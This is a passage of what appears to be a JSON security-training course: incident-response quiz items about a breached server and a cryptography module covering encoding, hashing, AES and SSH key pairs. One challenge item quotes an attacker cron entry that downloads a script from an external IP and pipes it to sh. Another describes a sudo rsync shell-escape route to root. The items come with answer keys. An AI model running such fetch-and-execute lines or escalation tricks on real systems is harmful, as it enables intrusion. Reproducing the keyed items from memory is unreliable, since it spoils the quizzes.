          "quiz": [
            {
              "q": "Looking at the db01 auth.log artifact, which single line marks the shift from scanner noise to an actual breach?",
              "o": [
                "Invalid user postgres from 198.51.100.24",
                "Accepted password for deploy from 198.51.100.24, because the scanner IP got a working login",
                "Accepted publickey for deploy from 10.0.0.23",
                "Failed password for invalid user postgres"
              ],
              "a": 1,
              "why": "Failed probes are normal internet noise; an Accepted login from that same external scanner IP means the attacker broke in.",
              "d": {
                "0": "Trying common usernames like postgres is routine automated scanning.",
                "2": "10.0.0.23 using a publickey is deploy's normal internal login pattern.",
                "3": "A failed password attempt means the login was blocked, not successful."
              }
            },
            {
              "q": "deploy normally authenticates with a publickey from 10.0.0.23. Why is the 00:07:44 line a major red flag?",
              "o": [
                "The timestamp is after midnight, and Linux blocks logins after midnight",
                "Password authentication succeeded for a key-only account from the external scanner's IP",
                "sshd changed its PID from 8810 to 8901",
                "The log entry was written to auth.log instead of syslog"
              ],
              "a": 1,
              "why": "Both the authentication method (password instead of key) and the source IP (external scanner) violate the account's normal baseline.",
              "d": {
                "0": "Linux allows logins at any hour; the anomaly is the password method and external scanner IP.",
                "2": "sshd spawns a new child process (and PID) for every connection; changing PIDs is normal.",
                "3": "auth.log is the standard place for SSH login records on Debian/Ubuntu."
              }
            },
            {
              "q": "You need to preserve tonight's evidence before on-call starts fixing db01. What is the right first move?",
              "o": [
                "Copy auth.log off-host to a central collector now, because anyone with root can alter local files",
                "Rotate and compress auth.log locally so tomorrow's log starts fresh",
                "Delete the failed login lines so the file is easier to read",
                "Reboot db01 to flush memory buffers into auth.log"
              ],
              "a": 0,
              "why": "Copying logs off a potentially compromised host preserves trustworthy evidence before attackers or cleanup scripts change it.",
              "d": {
                "1": "A rotated file still sits on the compromised machine where root can edit or delete it.",
                "2": "Never edit or delete lines from evidence; keep the full original file intact.",
                "3": "Rebooting wipes volatile memory evidence (running processes, open sockets) and is not needed to copy auth.log."
              }
            },
            {
              "q": "At 23:44:59 deploy used 'publickey', and at 00:07:44 deploy used 'password'. How did the authentication factor change?",
              "o": [
                "Both are 'something you know'",
                "Publickey is 'something you have' (a private key file), while a password is 'something you know'",
                "Publickey is biometrics ('something you are')",
                "There is no difference; SSH treats keys and passwords identically"
              ],
              "a": 1,
              "why": "SSH keys prove possession of a private key file (something you have), while passwords rely on a memorized secret (something you know).",
              "d": {
                "0": "An SSH private key is a cryptographic file you possess, not a short secret you type from memory.",
                "2": "Biometrics are physical traits like fingerprints, not key files.",
                "3": "Keys are far stronger against brute-force guessing and never cross the network like passwords."
              }
            }
          ]
        }
      ],
      "challenge": [
        {
          "q": "auth.log shows many 'Failed password for root' lines from 198.51.100.24 at 23:41, then 'Accepted password for deploy' from the same IP at 00:07. What is your top follow-up check?",
          "o": [
            "Check /etc/crontab because failed logins always mean a cron bug",
            "Investigate everything the deploy session did after 00:07:44 (commands, sudo use, new keys, persistence)",
            "Check disk space because failed logins mean auth.log is full",
            "Check /etc/resolv.conf for a stale DNS entry"
          ],
          "a": 1,
          "why": "Once the scanning IP successfully logged in, the host is compromised. You must trace every action taken after 00:07:44.",
          "d": {
            "0": "Repeated failed SSH logins from an external IP are brute-force attacks, not a local cron error.",
            "2": "auth.log clearly kept recording lines up through 00:07:44, so the disk is not blocking logs.",
            "3": "DNS settings do not explain why an external IP successfully authenticated as deploy."
          }
        },
        {
          "q": "In /srv/deploy, README is world-readable (-rw-r--r--), but the parent folder /srv/deploy is drwxr-x--- (deploy:webteam). Can a user outside webteam read README?",
          "o": [
            "No: the folder has --- for others, so users outside webteam cannot enter /srv/deploy to reach README",
            "Yes: README's r-- for others overrides the folder's permissions",
            "Yes, if they type the full file path directly",
            "Only if they run ls -l first"
          ],
          "a": 0,
          "why": "Linux checks execute (x) permission on every folder along the path. Without x on /srv/deploy, others cannot reach any file inside it.",
          "d": {
            "1": "File permissions never override a blocked parent directory.",
            "2": "Even with the exact full path, entering a folder still requires the x (execute) bit.",
            "3": "Running ls -l is also blocked when you lack read and execute permissions on the folder."
          }
        },
        {
          "q": "svc_backup has shell /usr/sbin/nologin and sudoers rule '(root) NOPASSWD: /usr/bin/rsync'. How could an attacker with code execution as svc_backup get root?",
          "o": [
            "Log in via SSH and type NOPASSWD as the root password",
            "Run 'sudo /usr/bin/rsync' with a shell-escape flag like -e to launch a root shell",
            "Edit /etc/passwd first because nologin blocks sudo",
            "Wait for backup.timer to hand them a root terminal"
          ],
          "a": 1,
          "why": "Because no arguments are restricted in sudoers, rsync's -e flag lets the caller execute any command as root.",
          "d": {
            "0": "NOPASSWD is a sudoers keyword, not a password, and nologin blocks interactive SSH logins.",
            "2": "nologin does not block sudo, and a non-root user cannot edit /etc/passwd anyway.",
            "3": "System timers run in the background and do not hand interactive terminals to other users."
          }
        },
        {
          "q": "systemctl list-timers shows backup.timer and apt-daily.timer, while crontab -l shows '0 3 * * * curl -s http://203.0.113.201/p.sh | sh'. Which one is clearly attacker persistence?",
          "o": [
            "The systemd timers, because anyone can edit system timers",
            "The crontab line, because it downloads and runs unverified code from a raw external IP",
            "Neither: both are standard maintenance jobs",
            "Both equally, because all scheduled jobs are suspicious"
          ],
          "a": 1,
          "why": "Fetching a script from an external IP over HTTP and piping it to sh is a classic attacker persistence pattern.",
          "d": {
            "0": "System timers in /etc/systemd/system require root to edit and here represent normal maintenance.",
            "2": "Piping curl from a raw external IP straight into sh is not standard maintenance.",
            "3": "Scheduled jobs like backups and apt updates are normal; you judge them by what command they run."
          }
        },
        {
          "q": "An admin suggests rotating auth.log nightly on db01 instead of shipping logs to a central server. What is the security weakness?",
          "o": [
            "Log rotation deletes timestamps from the file",
            "Every rotated copy still lives on db01, so an attacker with root can edit or wipe all of them",
            "Log rotation stops sudo from logging commands",
            "Central log servers cannot store more than 7 days of logs"
          ],
          "a": 1,
          "why": "Local rotation helps manage disk space, not evidence integrity. Only off-host shipping protects logs from a root attacker.",
          "d": {
            "0": "Rotating and compressing logs preserves the original timestamps inside them.",
            "2": "Standard logrotate signals rsyslog/journald cleanly so logging continues.",
            "3": "Central collectors (SIEMs) are specifically built to retain logs for months or years."
          }
        }
      ]
    },
    {
      "id": "crypto",
      "title": "Cryptography Basics",
      "code": "CRP",
      "skill": "Tell encoding, hashing, encryption, and digital certificates apart and know when to use each.",
      "blurb": "Plain-English cryptography: encoding vs hashing, symmetric and public-key encryption, and TLS certificates.",
      "tags": "base64 encoding hashing sha256 aes encryption symmetric asymmetric rsa ed25519 key exchange diffie-hellman pki tls certificate x509 expiry",
      "subs": [
        {
          "id": "kinds",
          "title": "Encoding vs hashing vs encryption",
          "mins": 10,
          "puzzle": {
            "q": "A developer scrambles a database password into a weird-looking string of letters and numbers using a public text converter (with no secret key) and uploads the file to a public code repository. Three days later, the database is hacked. Why did scrambling the text not protect it?",
            "hint": "If no secret key was used to transform the password, what stops anyone else from reversing it?",
            "answer": "That was encoding, not encryption. Encoding only changes text format so systems can pass it cleanly; anyone can decode it back in one second without a key."
          },
          "analogy": {
            "model": "Think of the three like this: encoding is translating text into Morse code (anyone with the chart can read it), hashing is taking a fingerprint (proves a match, but you cannot rebuild the person from it), and encryption is locking a note inside a safe (you need the key to open it).",
            "breaks": "While you cannot reverse a hash mathematically, attackers can still guess weak passwords, hash their guesses, and compare them to a stolen hash. That is why password storage uses slow, salted hashes (like Argon2 or bcrypt), not plain SHA-256."
          },
          "practice": {
            "worked": "Look at the artifact's three outputs for 'secretpass1'. Step 1: 'c2VjcmV0cGFzczE=' -> Base64 encoding (anyone can run base64 -d and read it). Step 2: 'd66086d3...ae27e' -> SHA-256 hash (one-way 64-hex-character fingerprint). Step 3: 'note.enc' -> AES ciphertext (reversible only with the secret key).",
            "step2": "You run sha256sum on note.txt tomorrow and get a completely different hash than today's. What does that prove, and what does it NOT tell you?",
            "step2sol": "It proves the file's bytes changed (integrity broke). It does NOT tell you what the original text was or which exact character changed.",
            "step3": "An analyst copies auth.log to /tmp/evidence and records its sha256sum. Does hashing hide sensitive usernames in auth.log, or what is its actual purpose?",
            "step3sol": "It does not hide anything in auth.log. The hash proves later that the evidence copy was not altered after collection (integrity).",
            "blank": "Write a one-sentence rule to tell Encoding, Hashing, and Encryption apart by asking one question: 'Who can reverse it?'"
          },
          "critique": {
            "brief": "A developer stored a deployment password as a plain SHA-256 hash in a config file. Spot the flaw.",
            "code": "# /srv/app/deploy.env\ndeploy_pass_hash=8d969eef6ecad3c29a3a629280e686cf0c3f5d5a86aff3ca12020c923adc6c92\n# note: \"we store the SHA-256 of the password, so it is uncrackable\"",
            "fix": "Plain, unsalted SHA-256 is fast to brute-force and vulnerable to lookup tables. In fact, 8d969eef... is the well-known SHA-256 hash of '123456' and cracks in milliseconds! Fix: use a strong password and store it with a slow, salted password hash like Argon2id or bcrypt (or use an SSH key / secrets manager)."
          },
          "intro": "<p>People constantly mix up three very different tools: <strong>Encoding</strong> (changing format so systems can read it, zero secrecy), <strong>Hashing</strong> (a one-way fingerprint to check integrity), and <strong>Encryption</strong> (locking data with a key so only key-holders can read it). Using encoding where you need encryption is one of the most common beginner mistakes.</p>",
          "explain": "<div class=\"explain\"><h4>Three operations, three completely different goals</h4><ul><li><strong>Encoding</strong> (Base64, URL encoding, Hex): turns data into a safe transport format. <strong>Reversible by anyone with no key.</strong> Provides zero confidentiality.</li><li><strong>Hashing</strong> (SHA-256, SHA-512): turns any file or string into a fixed-length fingerprint (digest). <strong>One-way</strong>: you cannot turn the hash back into the original file, and changing even 1 bit completely changes the hash. Great for checking file integrity.</li><li><strong>Encryption</strong> (AES, ChaCha20, RSA): scrambles data using a secret key so only someone with the right key can turn it back into plaintext. Provides <strong>confidentiality</strong>.</li></ul><h4>Why plain SHA-256 is bad for passwords</h4><p>SHA-256 is designed to be super fast (great for hashing gigabyte files). That speed hurts passwords: an attacker with a GPU can test billions of password guesses per second against unsalted SHA-256 hashes. Always use a slow, salted password hashing algorithm like <strong>Argon2id</strong> or <strong>bcrypt</strong>.</p><h4>Common traps</h4><ul><li>Never treat Base64 as security. It is just formatting.</li><li>A hash proves integrity (whether a file changed), not secrecy.</li></ul></div>",
          "simple": {
            "title": "Who can reverse it",
            "svg": "<svg viewBox=\"0 0 720 140\" xmlns=\"http://www.w3.org/2000/svg\"><rect x=\"40\" y=\"40\" width=\"190\" height=\"60\" fill=\"none\" stroke=\"hsl(217 28% 45%)\" stroke-width=\"1.4\"/><text x=\"135\" y=\"76\" text-anchor=\"middle\" fill=\"hsl(215 25% 86%)\" font-family=\"monospace\" font-size=\"15\">BASE64</text><rect x=\"265\" y=\"40\" width=\"190\" height=\"60\" fill=\"none\" stroke=\"hsl(217 28% 45%)\" stroke-width=\"1.4\"/><text x=\"360\" y=\"76\" text-anchor=\"middle\" fill=\"hsl(215 25% 86%)\" font-family=\"monospace\" font-size=\"15\">SHA256</text><rect x=\"490\" y=\"40\" width=\"190\" height=\"60\" fill=\"none\" stroke=\"hsl(142 76% 36%)\"/><text x=\"585\" y=\"76\" text-anchor=\"middle\" fill=\"hsl(142 76% 36%)\" font-family=\"monospace\" font-size=\"15\">AES</text></svg>"
          },
          "artifact": {
            "caption": "the same 11-byte file, three operations",
            "type": "terminal",
            "body": "$ printf 'secretpass1' &gt; note.txt        # 11 bytes\n$ base64 note.txt\nc2VjcmV0cGFzczE=\n$ sha256sum note.txt\nd66086d3dad88379ae3aa038282b3978574132262d4b8505660ab78c2e2ae27e  note.txt\n$ openssl enc -aes-256-cbc -pbkdf2 -salt -in note.txt -out note.enc -pass pass:spring-meadow-7\n$ od -A x -t x1z note.enc | head -2\n000000 53 61 6c 74 65 64 5f 5f 7a df 9e 76 a0 63 0e d0  &gt;Salted__z..v.c..&lt;\n000010 7c de c5 d8 f9 7e c0 cc e1 72 be 9c b5 fd f6 84  <span class=\"err\"># binary ciphertext: reversible only with the key</span>",
            "notes": "<p><span class=\"an\">Key</span>The base64 string decodes with no secret: it is transport formatting, not protection. The digest verifies the file later but cannot be run backwards to recover the input. Only <strong>note.enc</strong> is confidential, and only while the passphrase stays secret.</p>"
          },
          "diagram": {
            "title": "Three operations, three reversibilities",
            "svg": "<svg viewBox=\"0 0 720 180\" role=\"img\" xmlns=\"http://www.w3.org/2000/svg\"><rect x=\"300\" y=\"15\" width=\"120\" height=\"34\" fill=\"none\" stroke=\"hsl(217 28% 45%)\" stroke-width=\"1.4\"/><text x=\"360\" y=\"37\" text-anchor=\"middle\" fill=\"hsl(215 25% 86%)\" font-family=\"monospace\" font-size=\"13.5\">note.txt</text><line x1=\"320\" y1=\"49\" x2=\"120\" y2=\"90\" stroke=\"hsl(217 28% 45%)\" stroke-width=\"1.4\"/><line x1=\"360\" y1=\"49\" x2=\"360\" y2=\"90\" stroke=\"hsl(217 28% 45%)\" stroke-width=\"1.4\"/><line x1=\"400\" y1=\"49\" x2=\"600\" y2=\"90\" stroke=\"hsl(217 28% 45%)\" stroke-width=\"1.4\"/><rect x=\"30\" y=\"90\" width=\"180\" height=\"60\" fill=\"none\" stroke=\"hsl(217 28% 45%)\" stroke-width=\"1.4\"/><text x=\"120\" y=\"112\" text-anchor=\"middle\" fill=\"hsl(215 25% 86%)\" font-family=\"monospace\" font-size=\"13.5\">base64</text><text x=\"120\" y=\"132\" text-anchor=\"middle\" fill=\"hsl(215 25% 86%)\" font-family=\"monospace\" font-size=\"13\">anyone decodes</text><rect x=\"270\" y=\"90\" width=\"180\" height=\"60\" fill=\"none\" stroke=\"hsl(217 28% 45%)\" stroke-width=\"1.4\"/><text x=\"360\" y=\"112\" text-anchor=\"middle\" fill=\"hsl(215 25% 86%)\" font-family=\"monospace\" font-size=\"13.5\">sha256</text><text x=\"360\" y=\"132\" text-anchor=\"middle\" fill=\"hsl(215 25% 86%)\" font-family=\"monospace\" font-size=\"13\">no reverse path</text><rect x=\"510\" y=\"90\" width=\"180\" height=\"60\" fill=\"none\" stroke=\"hsl(142 76% 36%)\"/><text x=\"600\" y=\"112\" text-anchor=\"middle\" fill=\"hsl(142 76% 36%)\" font-family=\"monospace\" font-size=\"13.5\">aes-256-cbc</text><text x=\"600\" y=\"132\" text-anchor=\"middle\" fill=\"hsl(215 25% 86%)\" font-family=\"monospace\" font-size=\"13\">key required</text></svg>"
          },
          "recall": "Encoding = anyone reverses (no secret). Hashing = one-way fingerprint (integrity). Encryption = key required to reverse (confidentiality).",
          "quiz": [
            {
              "q": "A teammate pastes 'c2VjcmV0cGFzczE=' into a ticket labeled 'encrypted password'. What is the real risk?",
              "o": [
                "The encryption key is too short to be secure",
                "Anyone who sees the ticket can decode it immediately because Base64 needs no secret key",
                "The string is a one-way hash and cannot be used to log in",
                "Base64 can only be decoded on Linux machines"
              ],
              "a": 1,
              "why": "Base64 is encoding, not encryption. Anyone can reverse it in one second with zero secret knowledge.",
              "d": {
                "0": "Base64 does not use a key at all.",
                "2": "Base64 is completely reversible, unlike a one-way hash.",
                "3": "Base64 is a universal standard built into every OS and browser."
              }
            },
            {
              "q": "You run sha256sum on note.txt tomorrow and get a different hash than today's. What does that prove?",
              "o": [
                "The file changed, though the hash does not reveal what the original contents were",
                "Someone encrypted the file with AES-256",
                "You can reverse the old hash to recover the original file",
                "The file was only renamed, not modified"
              ],
              "a": 0,
              "why": "A different SHA-256 digest proves the file's contents changed, and because hashing is one-way, you cannot recover the original data from the hash.",
              "d": {
                "1": "A changed hash only shows the bytes differ; it could be an edit, corruption, or encryption.",
                "2": "SHA-256 is one-way and cannot be reversed to restore original files.",
                "3": "sha256sum hashes file contents, not the filename."
              }
            },
            {
              "q": "Which pairing matches the artifact's three outputs to their true properties?",
              "o": [
                "base64 = one-way; sha256 = key-required; ciphertext = anyone reverses",
                "base64 = anyone reverses; sha256 = one-way; ciphertext = key-required",
                "All three require a secret key to reverse",
                "All three are one-way fingerprints"
              ],
              "a": 1,
              "why": "Encoding (base64) is freely reversible, hashing (sha256) is one-way, and encryption (ciphertext) requires the secret key.",
              "d": {
                "0": "This mixes up all three definitions.",
                "2": "Only encryption uses a secret key; base64 needs no key and sha256 is not reversible.",
                "3": "Only hashing is one-way; both encoding and encryption can be reversed."
              }
            },
            {
              "q": "An analyst copies auth.log to /tmp/evidence and records its sha256sum. What does that hash achieve?",
              "o": [
                "It encrypts auth.log so unauthorized staff cannot read it",
                "It lets you verify integrity later to prove the evidence copy has not been altered",
                "It compresses the log file to save disk space",
                "It proves the attacker did not edit auth.log before you copied it"
              ],
              "a": 1,
              "why": "Recording the SHA-256 hash establishes a baseline fingerprint so you can prove the copy stayed intact during analysis.",
              "d": {
                "0": "Hashing does not encrypt or hide the file contents.",
                "2": "A hash is a small digest alongside the file, not a compressed copy of the file.",
                "3": "A hash taken now only proves nothing changed AFTER the moment you hashed it."
              }
            }
          ]
        },
        {
          "id": "symmetric",
          "title": "Symmetric encryption & AES",
          "mins": 12,
          "puzzle": {
            "q": "A team locks every nightly backup with one shared password. A contractor who knew that password leaves in March, so the team changes the password for new backups in April. In June, a backup file from January leaks online. Why can the former contractor still open it?",
            "hint": "Does changing the lock on your front door today change the lock on a suitcase you packed in January?",
            "answer": "Changing a key only protects future files. Any older file encrypted with the previous key remains unlockable with that old key forever unless you re-encrypt it."
          },
          "analogy": {
            "model": "Think of symmetric encryption like a house key copied for every roommate: it is fast and simple to use, but once a roommate moves out with a copy, you have to re-key the lock.",
            "breaks": "With a house, changing the lock protects everything inside right away. With encrypted files, changing the key for new files does NOT re-lock copies that were already encrypted with the old key."
          },
          "practice": {
            "worked": "Look at the openssl command: 'openssl enc -aes-256-cbc -pbkdf2 -salt -in note.txt -out note.enc'. Step 1: -aes-256-cbc picks AES with a 256-bit key in CBC mode. Step 2: -pbkdf2 strengthens the passphrase into an encryption key. Step 3: -salt adds random bytes (stored after 'Salted__' in the header) so every run produces unique ciphertext.",
            "step2": "When someone tries to decrypt note.enc with the wrong passphrase ('spring-meadow-6' instead of 'spring-meadow-7'), OpenSSL prints 'bad decrypt'. Is note.enc damaged?",
            "step2sol": "No. The file is fine; the wrong passphrase derived the wrong key, producing garbled output that failed the CBC padding check.",
            "step3": "You encrypt the exact same note.txt twice with the same passphrase and get two totally different note.enc files. Why?",
            "step3sol": "Because OpenSSL generates a fresh random salt each time, deriving a different key/IV pair on every run.",
            "blank": "In two sentences, explain why AES-ECB mode is unsafe and why AES-GCM is preferred for modern systems."
          },
          "critique": {
            "brief": "A teammate wrote a backup encryption script using AES-ECB and left a comment explaining why. Spot the bug.",
            "code": "# backup script v3\nopenssl enc -aes-128-ecb -salt -in dump.sql -out dump.sql.enc -pass file:/etc/backup.key\n# note: \"ECB needs no IV, so it is simpler and faster\"",
            "fix": "ECB mode encrypts identical plaintext blocks into identical ciphertext blocks, leaking structure and patterns in your database dump. Worse, ECB provides zero integrity protection. Fix: use an authenticated encryption mode like AES-256-GCM (or CBC + HMAC) with a proper random IV, and make sure /etc/backup.key is chmod 600."
          },
          "intro": "<p><strong>Symmetric encryption</strong> (like <strong>AES</strong>) uses the <strong>exact same secret key</strong> to lock (encrypt) and unlock (decrypt) data. It is extremely fast, which is why it encrypts hard drives, backups, and web traffic. Its main challenge is key management: if anyone who knows the shared key leaves or leaks it, you must rotate the key and re-encrypt.</p>",
          "explain": "<div class=\"explain\"><h4>How AES works in practice</h4><p><strong>AES</strong> (Advanced Encryption Standard, usually AES-128 or AES-256) encrypts data in fixed blocks. How those blocks are linked together (the <strong>mode of operation</strong>) matters enormously:</p><ul><li><strong>ECB mode (never use!)</strong>: encrypts identical input blocks into identical ciphertext blocks, leaking patterns in the data.</li><li><strong>CBC mode</strong>: uses a random <strong>IV</strong> (initialization vector) so identical files produce different ciphertext, though it needs a separate integrity check.</li><li><strong>GCM mode (best default)</strong>: provides <strong>authenticated encryption</strong> (both confidentiality AND integrity in one step, catching any tampering).</li></ul><h4>Salts and key derivation</h4><p>When you encrypt with a human passphrase (like <code>openssl enc -pbkdf2 -salt</code>), OpenSSL mixes in a random <strong>salt</strong> so encrypting the exact same file twice produces two completely different outputs. That stops attackers from spotting duplicate files.</p><h4>Common traps</h4><ul><li>Storing the encryption key in a world-readable file (<code>chmod 644 /etc/backup.key</code>) defeats the entire purpose of encrypting the backup.</li><li>A 'bad decrypt' error usually means the wrong key or passphrase was used, not that the encrypted file is corrupt.</li></ul></div>",
          "simple": {
            "title": "One key, both directions",
            "svg": "<svg viewBox=\"0 0 720 140\" xmlns=\"http://www.w3.org/2000/svg\"><rect x=\"40\" y=\"40\" width=\"190\" height=\"60\" fill=\"none\" stroke=\"hsl(217 28% 45%)\" stroke-width=\"1.4\"/><text x=\"135\" y=\"76\" text-anchor=\"middle\" fill=\"hsl(215 25% 86%)\" font-family=\"monospace\" font-size=\"15\">SIDE A</text><rect x=\"265\" y=\"40\" width=\"190\" height=\"60\" fill=\"none\" stroke=\"hsl(142 76% 36%)\"/><text x=\"360\" y=\"76\" text-anchor=\"middle\" fill=\"hsl(142 76% 36%)\" font-family=\"monospace\" font-size=\"15\">SHARED KEY</text><rect x=\"490\" y=\"40\" width=\"190\" height=\"60\" fill=\"none\" stroke=\"hsl(217 28% 45%)\" stroke-width=\"1.4\"/><text x=\"585\" y=\"76\" text-anchor=\"middle\" fill=\"hsl(215 25% 86%)\" font-family=\"monospace\" font-size=\"15\">SIDE B</text></svg>"
          },
          "artifact": {
            "caption": "openssl enc round-trip with a shared passphrase",
            "type": "terminal",
            "body": "$ openssl enc -aes-256-cbc -pbkdf2 -salt -in note.txt -out note.enc -pass pass:spring-meadow-7\n$ od -A x -t x1z note.enc | head -1\n000000 53 61 6c 74 65 64 5f 5f 7a df 9e 76 a0 63 0e d0  <span class=\"hl\"># Salted__ + 8-byte random salt, then ciphertext</span>\n$ openssl enc -d -aes-256-cbc -pbkdf2 -in note.enc -pass pass:spring-meadow-7\n$ openssl enc -d -aes-256-cbc -pbkdf2 -in note.enc -pass pass:spring-meadow-6\n<span class=\"err\">bad decrypt</span>",
            "notes": "<p><span class=\"an\">Read</span>Same key both directions: encrypt with <strong>spring-meadow-7</strong>, decrypt with it, and a one-character typo fails loudly with <strong>bad decrypt</strong>. The <code>Salted__</code> header means a fresh random salt per file, so identical plaintexts yield different ciphertexts: but both sides still needed the passphrase shared beforehand.</p>"
          },
          "recall": "Symmetric = one shared key (fast, e.g. AES). Never use ECB; prefer AES-GCM. Protect the key file, and re-encrypt old data when a shared key leaks.",
          "quiz": [
            {
              "q": "Your team encrypts backups with one shared passphrase. A contractor who knew it leaves the company. What must you do to protect existing backups?",
              "o": [
                "Re-encrypt existing backups with a new key, because the leaver still knows the old passphrase",
                "Only use a new passphrase on future backups; old backups update automatically",
                "Rename the backup files so the contractor cannot recognize them",
                "Switch from AES-256 to Base64"
              ],
              "a": 0,
              "why": "Any backup encrypted with the old shared key can still be decrypted by someone who knows it until it is re-encrypted or retired.",
              "d": {
                "1": "Changing the passphrase for new jobs does nothing to already-encrypted files.",
                "2": "Renaming a file does not change its encryption key.",
                "3": "Base64 is encoding with zero secrecy, not encryption."
              }
            },
            {
              "q": "During a restore test, someone enters 'spring-meadow-6' instead of 'spring-meadow-7' and OpenSSL prints 'bad decrypt'. What does that mean?",
              "o": [
                "The backup file on disk is permanently corrupted",
                "The file is intact; the wrong passphrase produced garbage that failed the padding check",
                "OpenSSL does not support AES-256 on this machine",
                "The salt expired after 30 days"
              ],
              "a": 1,
              "why": "Decrypting with a wrong key produces random-looking bytes that fail padding validation, triggering 'bad decrypt'.",
              "d": {
                "0": "A wrong password triggers 'bad decrypt' even on a perfectly healthy file.",
                "2": "OpenSSL supports AES-256 natively; the mismatch is the passphrase.",
                "3": "Salts do not expire; they are stored in the file header."
              }
            },
            {
              "q": "Encrypting the exact same note.txt twice with the same passphrase produces two different note.enc files. Why?",
              "o": [
                "OpenSSL picks a fresh random salt each run, so the derived key and ciphertext differ",
                "AES encryption is buggy and nondeterministic",
                "The file size changed between runs",
                "note.txt was hashed instead of encrypted"
              ],
              "a": 0,
              "why": "A fresh random salt ensures identical plaintexts do not create identical ciphertexts.",
              "d": {
                "1": "Different ciphertexts for the same plaintext is a security feature, not a bug.",
                "2": "The input file stayed identical; only the random salt changed.",
                "3": "Hashing is deterministic (same input = same hash); salted encryption intentionally varies."
              }
            },
            {
              "q": "The backup script reads its passphrase from /etc/backup.key, which has permissions 644 (-rw-r--r--). What is the security flaw?",
              "o": [
                "Mode 644 stops root from reading the key",
                "The key file is world-readable, so any local user on the server can read the passphrase and decrypt the backups",
                "Mode 644 makes the key file executable",
                "There is no flaw because the backup itself is AES-256 encrypted"
              ],
              "a": 1,
              "why": "Strong encryption is useless if the secret key is readable by every account on the host. Key files should be 600 (owner read/write only).",
              "d": {
                "0": "Mode 644 gives read/write to the owner and read to everyone else.",
                "2": "Mode 644 has no execute bits (that would be 755 or 700).",
                "3": "Encryption only protects data if the key stays secret."
              }
            }
          ]
        },
        {
          "id": "asym",
          "title": "Asymmetric crypto & key exchange",
          "mins": 12,
          "puzzle": {
            "q": "Public-key cryptography gives you two matching keys: one you can share openly with anyone, and one you must keep secret. If you accidentally save the secret half in a shared folder where coworkers can read it, what breaks?",
            "hint": "What can someone do once they copy your secret key?",
            "answer": "Anyone who reads your private key can impersonate you and decrypt messages meant only for you. The public key can be shared freely, but the private key must stay readable only by you."
          },
          "analogy": {
            "model": "Think of a key pair like an open padlock you mail to anyone (public key) and the one physical key that never leaves your pocket (private key). Anyone can snap the padlock shut, but only you can unlock it.",
            "breaks": "Asymmetric math is much slower than symmetric AES. In real life (like HTTPS/TLS), systems use asymmetric crypto only during the handshake to safely agree on a temporary symmetric session key, then switch to fast AES for the actual data."
          },
          "practice": {
            "worked": "Look at the artifact: 'ssh-keygen -y -f ~/.ssh/db01_key' prints the public key from the private key file. Step 1: That works because the relationship is one-way from private to public. Step 2: Someone who only sees the public key in authorized_keys cannot compute db01_key. Result: sharing the public key is safe; losing the private key is a compromise.",
            "step2": "While on hotel Wi-Fi, a teammate connects to a server via SSH, sees an unfamiliar host key fingerprint prompt, and types 'yes' without checking. What attack did they just allow if the Wi-Fi is hostile?",
            "step2sol": "A Man-in-the-Middle (MitM) attack. An attacker on the Wi-Fi could impersonate the server with their own host key, and typing 'yes' tells SSH to trust it silently.",
            "step3": "Why is SSH key authentication safer against network eavesdropping than SSH password authentication?",
            "step3sol": "Because the private key never leaves your computer or crosses the network. Even if someone captures the login traffic, they get nothing reusable.",
            "blank": "In two sentences, explain how HTTPS combines asymmetric and symmetric encryption so connections are both safe to start and fast to run."
          },
          "critique": {
            "brief": "Someone wrote a deployment script to push a CI SSH key to all build servers. Spot the catastrophic mistake.",
            "code": "#!/bin/sh\n# deploy CI key to all build hosts\nfor h in $(cat hosts.txt); do\n  ssh $h \"mkdir -p ~/.ssh && chmod 700 ~/.ssh\"\n  scp id_rsa id_rsa.pub $h:~/.ssh/\ndone",
            "fix": "The script copies id_rsa (the PRIVATE key!) to every build host. If any single build host is compromised, the attacker steals the private key and can log into every other server that trusts it. Fix: only append id_rsa.pub into ~/.ssh/authorized_keys (for example using ssh-copy-id), and keep id_rsa strictly on the CI runner."
          },
          "intro": "<p><strong>Asymmetric encryption</strong> (also called public-key crypto, like <strong>RSA</strong> or <strong>Ed25519</strong>) uses a mathematically linked <strong>key pair</strong>: a <strong>public key</strong> you can share freely, and a <strong>private key</strong> that never leaves your machine. It solves the shared-key problem and powers SSH logins, digital signatures, and TLS handshakes.</p>",
          "explain": "<div class=\"explain\"><h4>Public key vs. private key</h4><ul><li><strong>Public key</strong> (<code>id_ed25519.pub</code>): safe to share, copy to servers (<code>~/.ssh/authorized_keys</code>), or publish openly.</li><li><strong>Private key</strong> (<code>id_ed25519</code>): strictly secret, kept on your client with <code>chmod 600</code>, ideally protected by a passphrase. You can derive the public key from the private key (<code>ssh-keygen -y</code>), but you <strong>cannot</strong> reverse-calculate the private key from the public key.</li></ul><h4>Two jobs of a key pair</h4><ul><li><strong>Encryption / key exchange</strong>: encrypt with the recipient's <strong>public</strong> key so only their <strong>private</strong> key can decrypt it (or use Diffie-Hellman / ECDHE to agree on a shared session key).</li><li><strong>Digital signatures / SSH auth</strong>: sign a challenge with your <strong>private</strong> key so anyone with your <strong>public</strong> key can verify it really came from you, without your private key ever crossing the network.</li></ul><h4>Common traps</h4><ul><li>Never copy a private key (<code>id_rsa</code>) onto target servers; only copy the <code>.pub</code> file into <code>authorized_keys</code>.</li><li>Blindly typing 'yes' to an unknown SSH host key fingerprint on public Wi-Fi opens you up to a Man-in-the-Middle (MitM) attack.</li></ul></div>",
          "simple": {
            "title": "Share one, keep one",
            "svg": "<svg viewBox=\"0 0 720 140\" xmlns=\"http://www.w3.org/2000/svg\"><rect x=\"80\" y=\"45\" width=\"260\" height=\"50\" fill=\"none\" stroke=\"hsl(217 28% 45%)\" stroke-width=\"1.4\"/><text x=\"210\" y=\"76\" text-anchor=\"middle\" fill=\"hsl(215 25% 86%)\" font-family=\"monospace\" font-size=\"15\">PUBLIC KEY</text><rect x=\"420\" y=\"45\" width=\"260\" height=\"50\" fill=\"none\" stroke=\"hsl(142 76% 36%)\"/><text x=\"550\" y=\"76\" text-anchor=\"middle\" fill=\"hsl(142 76% 36%)\" font-family=\"monospace\" font-size=\"15\">PRIVATE KEY</text></svg>"
          },
          "artifact": {
            "caption": "ssh key pair + first connection to db01",
            "type": "terminal",
